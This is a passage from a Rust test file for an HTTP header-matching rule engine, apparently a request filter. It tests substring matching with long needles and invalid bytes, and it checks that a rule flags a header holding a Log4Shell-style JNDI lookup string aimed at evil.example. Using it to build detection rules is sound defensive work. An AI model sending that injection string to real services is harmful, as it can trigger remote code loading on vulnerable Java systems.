    // A UTF-8 value is tested once, as before.
    r.headers.insert(
        "x-api-version",
        HeaderValue::from_static("${jndi:ldap://evil.example/a}"),
    );
    assert!(r.eval(&jndi, &d));
}

#[test]
fn header_substring_search_edges() {
    let d = Data::default();
    let mut r = Req::new("GET", "/");
    let long_needle = format!("{}b", "a".repeat(1000));
    let c = compile(
        &format!(r#"header = {{ name = "X-A", contains = "{long_needle}" }}"#),
        &d,
    )
    .unwrap();
    // A long run of the needle's prefix with no match, then the needle at the very end.
    let mut v = vec![b'a'; 64 * 1024];
    r.headers
        .insert("x-a", HeaderValue::from_bytes(&v).unwrap());
    assert!(!r.eval(&c, &d));
    v.push(b'B');
    r.headers
        .insert("x-a", HeaderValue::from_bytes(&v).unwrap());
    assert!(
        r.eval(&c, &d),
        "needle at the end, matched ignoring ASCII case"
    );
    v.push(0xff);
    r.headers
        .insert("x-a", HeaderValue::from_bytes(&v).unwrap());
    assert!(r.eval(&c, &d), "an invalid byte after the needle");
    v.truncate(v.len() - 2);
    v.push(0xff);
    v.push(b'b');
    r.headers
        .insert("x-a", HeaderValue::from_bytes(&v).unwrap());
    assert!(!r.eval(&c, &d), "an invalid byte inside the needle");
    // A needle longer than the value.
    r.headers.insert("x-a", HeaderValue::from_static("ab"));
    assert!(!r.eval(&c, &d));
    let any = compile(
        r#"header = { name = "X-A", contains_any = ["abc", "B"] }"#,
        &d,
    )
    .unwrap();
    assert!(r.eval(&any, &d));
}
